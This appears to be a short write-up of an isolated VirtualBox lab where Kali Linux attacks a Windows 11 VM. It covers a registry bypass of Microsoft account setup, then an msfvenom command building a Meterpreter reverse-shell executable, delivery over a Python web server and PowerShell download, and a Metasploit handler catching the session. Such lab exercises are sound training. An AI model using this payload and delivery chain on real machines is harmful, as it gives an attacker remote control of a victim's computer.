\# Isolated Windows 11 \& Kali Linux Cybersecurity Lab



A complete, end-to-end documentation of a local, isolated penetration testing lab built using Oracle VirtualBox.



\## 1. Windows 11 VM Setup \& OOBE Bypass

\* \*\*Registry Bypass:\*\* Modified the Windows Out-Of-Box Experience (OOBE) via Registry Editor (`Shift + F10`) to bypass forced internet and Microsoft account requirements.

\* \*\*Registry Keys Added:\*\* Created DWORD values for `BypassNRO` and `HideOnlineAccountScreens` set to `1`.

\* \*\*Local Account Creation:\*\* Created an offline local user profile named `NotPetya` with diagnostic privacy telemetry toggled off.



\## 2. Network Configuration \& Verification

\* \*\*Windows 11 IP:\*\* Verified static/dynamic internal IP address as `192.168.162.51` with no external gateway.

\* \*\*Kali Linux IP:\*\* Verified interface (`eth1`) IP address as `192.168.162.52` on the same internal network.



\## 3. Payload Generation (MSFvenom)

\* \*\*Exploit Crafting:\*\* Generated a custom 64-bit Windows Meterpreter reverse shell payload using MSFvenom on Kali Linux:

&#x20; `msfvenom -p windows/x64/meterpreter/reverse\_tcp LHOST=192.168.162.52 LPORT=4444 -f exe -o /tmp/payload.exe`



\## 4. Hosting \& Delivery

\* \*\*HTTP Server:\*\* Started a local Python web server (`python3 -m http.server 8000`) from Kali's temporary directory.

\* \*\*PowerShell Download:\*\* Used PowerShell on the Windows 11 target to download the executable via `Invoke-WebRequest`.



\## 5. Exploit Execution \& Listener

\* \*\*Metasploit Handler:\*\* Configured `exploit/multi/handler` inside `msfconsole` matching the payload, LHOST, and LPORT parameters.

\* \*\*Session Establishment:\*\* Executed the payload on the Windows target, successfully catching the callback and opening \*\*Meterpreter session 1\*\*.

